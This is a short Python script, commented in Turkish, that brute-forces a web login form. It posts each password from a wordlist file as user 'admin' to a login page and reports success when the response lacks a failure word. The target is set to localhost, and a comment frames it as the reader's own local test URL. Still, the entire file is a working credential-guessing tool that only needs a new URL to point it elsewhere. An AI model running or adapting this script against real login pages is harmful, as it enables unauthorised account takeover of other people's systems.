import requests

url = "http://localhost/login.php" # Kendi yerel test URL'niz
username = "admin"
wordlist_file = "passwords.txt"

def brute_force_web():
    try:
        with open(wordlist_file, 'r') as file:
            for line in file:
                password = line.strip()
                
                # Giriş formunun gönderdiği veriler (Form Data)
                # Tarayıcının "İncele -> Network" kısmından bu isimleri doğrulamalısın
                data = {
                    'username': username,
                    'password': password,
                    'submit': 'Login'
                }
                
                # İsteği gönder
                response = requests.post(url, data=data)
                
                # Girişin başarısız olduğunu belirten bir kelimeyi kontrol et
                # (Örn: Sitede hatalı girişte "Hatalı şifre" veya "Login failed" yazıyorsa)
                if "failed" not in response.text.lower() and "hatalı" not in response.text.lower():
                    print(f"\n[+] BAŞARILI! Şifre: {password}")
                    return
                else:
                    print(f"[-] Denendi: {password} -> Başarısız")
                    
        print("\n[-] Wordlist bitti, doğru şifre bulunamadı.")
        
    except FileNotFoundError:
        print("[-] Şifre listesi dosyası bulunamadı.")

# brute_force_web() # Çalıştırmak için yorum satırını kaldırabilirsin
